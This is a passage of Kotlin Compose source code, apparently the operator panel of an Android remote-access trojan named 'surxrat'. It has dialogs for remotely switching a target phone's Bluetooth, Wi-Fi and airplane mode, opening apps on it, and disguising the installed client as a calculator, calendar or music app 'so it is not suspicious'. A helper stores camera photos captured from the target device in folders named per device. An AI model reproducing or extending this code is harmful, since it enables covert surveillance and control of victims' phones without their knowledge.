                            modifier = Modifier.weight(1f).verticalScroll(rememberScrollState()),
                            verticalArrangement = Arrangement.spacedBy(8.dp)
                        ) {
                            filteredApps.forEach { app ->
                                val appName = app["appName"]?.toString().orEmpty().ifBlank { "Aplikasi" }
                                val pkg = app["packageName"]?.toString().orEmpty()

                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color(0x18FFFFFF))
                                        .border(1.dp, Color.White.copy(alpha = 0.15f), RoundedCornerShape(14.dp))
                                        .padding(horizontal = 14.dp, vertical = 10.dp)
                                ) {
                                    Row(
                                        modifier = Modifier.fillMaxWidth(),
                                        verticalAlignment = Alignment.CenterVertically,
                                        horizontalArrangement = Arrangement.SpaceBetween
                                    ) {
                                        Row(
                                            modifier = Modifier.weight(1f),
                                            verticalAlignment = Alignment.CenterVertically
                                        ) {
                                            Box(
                                                modifier = Modifier
                                                    .size(34.dp)
                                                    .clip(CircleShape)
                                                    .background(Color(0x25FFFFFF), CircleShape),
                                                contentAlignment = Alignment.Center
                                            ) {
                                                Icon(
                                                    imageVector = Icons.Outlined.Android,
                                                    contentDescription = null,
                                                    tint = Color(0xFF4DD0E1),
                                                    modifier = Modifier.size(18.dp)
                                                )
                                            }
                                            Spacer(modifier = Modifier.width(12.dp))
                                            Text(
                                                text = appName,
                                                fontWeight = FontWeight.SemiBold,
                                                fontSize = 13.sp,
                                                color = Color.White,
                                                maxLines = 1,
                                                overflow = TextOverflow.Ellipsis
                                            )
                                        }

                                        Spacer(modifier = Modifier.width(8.dp))

                                        Button(
                                            onClick = {
                                                coroutineScope.launch {
                                                    deviceRepository.openApp(adminUid, device.id, pkg)
                                                }
                                            },
                                            modifier = Modifier.height(34.dp),
                                            contentPadding = PaddingValues(horizontal = 12.dp, vertical = 0.dp),
                                            shape = RoundedCornerShape(10.dp),
                                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00E676))
                                        ) {
                                            Icon(
                                                imageVector = Icons.Outlined.OpenInNew,
                                                contentDescription = null,
                                                tint = Color.Black,
                                                modifier = Modifier.size(14.dp)
                                            )
                                            Spacer(modifier = Modifier.width(4.dp))
                                            Text(
                                                text = "Buka",
                                                color = Color.Black,
                                                fontWeight = FontWeight.Bold,
                                                fontSize = 11.sp
                                            )
                                        }
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showAppsDialog = false; dataSearchQuery = "" },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 20. BLUETOOTH DIALOG
    if (showBluetoothDialog) {
        val isBtOn = bluetoothStatus == "ON"
        Dialog(onDismissRequest = { showBluetoothDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(64.dp).clip(CircleShape)
                            .background(if (isBtOn) Color(0x352979FF) else Color(0x20FFFFFF), CircleShape)
                            .border(1.5.dp, if (isBtOn) Color(0xFF2979FF) else Color.White.copy(alpha = 0.4f), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Bluetooth, contentDescription = null, tint = if (isBtOn) Color(0xFF2979FF) else Color.White, modifier = Modifier.size(32.dp))
                    }
                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Kontrol Bluetooth", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
                    Spacer(modifier = Modifier.height(4.dp))
                    Text(text = if (isBtOn) "Status: AKTIF" else "Status: MATI", fontSize = 12.sp, color = if (isBtOn) Color(0xFF2979FF) else Color.White.copy(alpha = 0.7f))
                    Spacer(modifier = Modifier.height(18.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                bluetoothStatus = "ON"
                                coroutineScope.launch {
                                    deviceRepository.setBluetooth(adminUid, device.id, "ON")
                                }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (isBtOn) Color(0xFF2979FF) else Color(0x28FFFFFF))
                        ) {
                            Text("ON", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 14.sp)
                        }

                        Button(
                            onClick = {
                                bluetoothStatus = "OFF"
                                coroutineScope.launch {
                                    deviceRepository.setBluetooth(adminUid, device.id, "OFF")
                                }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (!isBtOn) Color(0xFFFF5252) else Color(0x28FFFFFF))
                        ) {
                            Text("OFF", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 14.sp)
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showBluetoothDialog = false },
                        modifier = Modifier.fillMaxWidth().height(42.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text("Tutup", color = Color.White)
                    }
                }
            }
        }
    }

    // 21. WIFI DIALOG
    if (showWifiControlDialog) {
        val isWifiOn = wifiStatus == "ON"
        Dialog(onDismissRequest = { showWifiControlDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(64.dp).clip(CircleShape)
                            .background(if (isWifiOn) Color(0x3500E676) else Color(0x20FFFFFF), CircleShape)
                            .border(1.5.dp, if (isWifiOn) Color(0xFF00E676) else Color.White.copy(alpha = 0.4f), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Wifi, contentDescription = null, tint = if (isWifiOn) Color(0xFF00E676) else Color.White, modifier = Modifier.size(32.dp))
                    }
                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Kontrol Wi-Fi", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
                    Spacer(modifier = Modifier.height(4.dp))
                    Text(text = if (isWifiOn) "Status: AKTIF" else "Status: MATI", fontSize = 12.sp, color = if (isWifiOn) Color(0xFF00E676) else Color.White.copy(alpha = 0.7f))
                    Spacer(modifier = Modifier.height(18.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                wifiStatus = "ON"
                                coroutineScope.launch {
                                    deviceRepository.setWifi(adminUid, device.id, "ON")
                                }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (isWifiOn) Color(0xFF00E676) else Color(0x28FFFFFF))
                        ) {
                            Text("ON", color = if (isWifiOn) Color.Black else Color.White, fontWeight = FontWeight.Bold, fontSize = 14.sp)
                        }

                        Button(
                            onClick = {
                                wifiStatus = "OFF"
                                coroutineScope.launch {
                                    deviceRepository.setWifi(adminUid, device.id, "OFF")
                                }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (!isWifiOn) Color(0xFFFF5252) else Color(0x28FFFFFF))
                        ) {
                            Text("OFF", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 14.sp)
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showWifiControlDialog = false },
                        modifier = Modifier.fillMaxWidth().height(42.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text("Tutup", color = Color.White)
                    }
                }
            }
        }
    }

    // 22. AIRPLANE MODE DIALOG
    if (showAirplaneDialog) {
        val isAirOn = airplaneStatus == "ON"
        Dialog(onDismissRequest = { showAirplaneDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(64.dp).clip(CircleShape)
                            .background(if (isAirOn) Color(0x35FF9100) else Color(0x20FFFFFF), CircleShape)
                            .border(1.5.dp, if (isAirOn) Color(0xFFFF9100) else Color.White.copy(alpha = 0.4f), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.AirplanemodeActive, contentDescription = null, tint = if (isAirOn) Color(0xFFFF9100) else Color.White, modifier = Modifier.size(32.dp))
                    }
                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Mode Pesawat", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
                    Spacer(modifier = Modifier.height(4.dp))
                    Text(text = if (isAirOn) "Status: AKTIF" else "Status: MATI", fontSize = 12.sp, color = if (isAirOn) Color(0xFFFF9100) else Color.White.copy(alpha = 0.7f))
                    Spacer(modifier = Modifier.height(18.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                airplaneStatus = "ON"
                                coroutineScope.launch {
                                    deviceRepository.setAirplaneMode(adminUid, device.id, "ON")
                                }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (isAirOn) Color(0xFFFF9100) else Color(0x28FFFFFF))
                        ) {
                            Text("ON", color = if (isAirOn) Color.Black else Color.White, fontWeight = FontWeight.Bold, fontSize = 14.sp)
                        }

                        Button(
                            onClick = {
                                airplaneStatus = "OFF"
                                coroutineScope.launch {
                                    deviceRepository.setAirplaneMode(adminUid, device.id, "OFF")
                                }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (!isAirOn) Color(0xFFFF5252) else Color(0x28FFFFFF))
                        ) {
                            Text("OFF", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 14.sp)
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showAirplaneDialog = false },
                        modifier = Modifier.fillMaxWidth().height(42.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text("Tutup", color = Color.White)
                    }
                }
            }
        }
    }

    // 23. DISGUISE APP DIALOG (SAMAR IKON & NAMA)
    if (showDisguiseDialog) {
        Dialog(onDismissRequest = { showDisguiseDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(22.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(64.dp).clip(CircleShape)
                            .background(Color(0x35E040FB), CircleShape)
                            .border(1.5.dp, Color(0xFFE040FB), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Lock, contentDescription = null, tint = Color(0xFFE040FB), modifier = Modifier.size(32.dp))
                    }
                    Spacer(modifier = Modifier.height(12.dp))
                    Text(text = "Samar Ikon & Nama", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
                    Spacer(modifier = Modifier.height(4.dp))
                    Text(
                        text = "Ubah ikon dan nama aplikasi client di launcher target agar tidak mencurigakan.",
                        fontSize = 12.sp,
                        color = Color.White.copy(alpha = 0.7f),
                        textAlign = androidx.compose.ui.text.style.TextAlign.Center
                    )
                    Spacer(modifier = Modifier.height(18.dp))

                    val options = listOf(
                        Triple("KALKULATOR", "Kalkulator", com.sisuryax.R.drawable.ic_disguise_calc),
                        Triple("KALENDER", "Kalender", com.sisuryax.R.drawable.ic_disguise_cal),
                        Triple("MUSIK", "Musik", com.sisuryax.R.drawable.ic_disguise_music),
                        Triple("ORIGINAL", "Bug Wa (Asli)", com.sisuryax.R.drawable.ic_sisuryax_logo)
                    )

                    options.forEach { (key, label, iconRes) ->
                        val isSelected = currentDisguise == key
                        Button(
                            onClick = {
                                currentDisguise = key
                                coroutineScope.launch {
                                    deviceRepository.setAppDisguise(adminUid, device.id, key)
                                }
                            },
                            modifier = Modifier.fillMaxWidth().padding(vertical = 4.dp).height(50.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(
                                containerColor = if (isSelected) Color(0xFFE040FB).copy(alpha = 0.45f) else Color(0x20FFFFFF)
                            ),
                            border = BorderStroke(
                                1.5.dp,
                                if (isSelected) Color(0xFFE040FB) else Color.White.copy(alpha = 0.15f)
                            )
                        ) {
                            Row(
                                modifier = Modifier.fillMaxWidth(),
                                verticalAlignment = Alignment.CenterVertically,
                                horizontalArrangement = Arrangement.Start
                            ) {
                                androidx.compose.foundation.Image(
                                    painter = androidx.compose.ui.res.painterResource(id = iconRes),
                                    contentDescription = null,
                                    modifier = Modifier.size(28.dp).clip(CircleShape)
                                )
                                Spacer(modifier = Modifier.width(14.dp))
                                Text(
                                    text = label,
                                    color = Color.White,
                                    fontWeight = if (isSelected) FontWeight.Bold else FontWeight.Medium,
                                    fontSize = 14.sp
                                )
                                Spacer(modifier = Modifier.weight(1f))
                                if (isSelected) {
                                    Text("● AKTIF", color = Color(0xFFE040FB), fontWeight = FontWeight.Bold, fontSize = 11.sp)
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    Button(
                        onClick = { showDisguiseDialog = false },
                        modifier = Modifier.fillMaxWidth().height(42.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text("Tutup", color = Color.White)
                    }
                }
            }
        }
    }
}

@Composable
private fun SpecItemBox(
    icon: ImageVector,
    label: String,
    value: String,
    modifier: Modifier = Modifier
) {
    Box(
        modifier = modifier
            .clip(RoundedCornerShape(14.dp))
            .background(Color(0x22FFFFFF))
            .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(14.dp))
            .padding(horizontal = 12.dp, vertical = 10.dp)
    ) {
        Row(verticalAlignment = Alignment.CenterVertically) {
            Icon(imageVector = icon, contentDescription = null, tint = Color.White.copy(alpha = 0.85f), modifier = Modifier.size(20.dp))
            Spacer(modifier = Modifier.width(10.dp))
            Column {
                Text(text = label, style = MaterialTheme.typography.bodySmall.copy(fontSize = 11.sp), color = Color.White.copy(alpha = 0.6f))
                Text(text = value, style = MaterialTheme.typography.bodyMedium.copy(fontWeight = FontWeight.SemiBold, fontSize = 13.sp), color = Color.White, maxLines = 1)
            }
        }
    }
}

@Composable
private fun ControlFeatureCard(
    icon: ImageVector,
    title: String,
    statusLabel: String,
    isActive: Boolean,
    activeColor: Color,
    modifier: Modifier = Modifier,
    onClick: () -> Unit
) {
    LiquidGlassCard(
        modifier = modifier.height(136.dp).clickable { onClick() },
        shape = RoundedCornerShape(22.dp)
    ) {
        Column(
            modifier = Modifier.fillMaxSize().padding(14.dp),
            horizontalAlignment = Alignment.CenterHorizontally,
            verticalArrangement = Arrangement.Center
        ) {
            Box(
                modifier = Modifier.size(46.dp).clip(CircleShape)
                    .background(if (isActive) activeColor.copy(alpha = 0.25f) else Color(0x25FFFFFF), CircleShape)
                    .border(1.5.dp, if (isActive) activeColor else Color.White.copy(alpha = 0.35f), CircleShape),
                contentAlignment = Alignment.Center
            ) {
                Icon(imageVector = icon, contentDescription = null, tint = if (isActive) activeColor else Color.White, modifier = Modifier.size(24.dp))
            }
            Spacer(modifier = Modifier.height(10.dp))
            Text(text = title, style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 13.sp, letterSpacing = 0.5.sp), color = Color.White)
            Spacer(modifier = Modifier.height(4.dp))
            Text(text = statusLabel, style = MaterialTheme.typography.labelSmall.copy(fontSize = 10.sp, fontWeight = FontWeight.SemiBold), color = if (isActive) activeColor else Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)
        }
    }
}

private suspend fun saveCapturedPhoto(
    context: android.content.Context,
    base64: String,
    facing: String,
    deviceName: String
): String? = kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
    try {
        val bytes = android.util.Base64.decode(base64, android.util.Base64.DEFAULT)
        val safeName = deviceName.replace(Regex("[^a-zA-Z0-9 _-]"), "").trim().replace(" ", "_").take(40)
        val dateStr = java.text.SimpleDateFormat("yyyyMMdd_HHmmss", java.util.Locale.US).format(java.util.Date())
        val fileName = "${facing}_${dateStr}.jpg"
        val dir = java.io.File(android.os.Environment.getExternalStorageDirectory(), "0/surxrat/kamera-reslut/$safeName")
        if (!dir.exists()) dir.mkdirs()
        if (!dir.exists()) {
            val fallbackDir = java.io.File("/sdcard/0/surxrat/kamera-reslut/$safeName")
            if (!fallbackDir.exists()) fallbackDir.mkdirs()
            val file = java.io.File(fallbackDir, fileName)
            file.writeBytes(bytes)
            return@withContext file.absolutePath
        }
        val file = java.io.File(dir, fileName)
        file.writeBytes(bytes)
        file.absolutePath
    } catch (_: Exception) {
        null
    }
}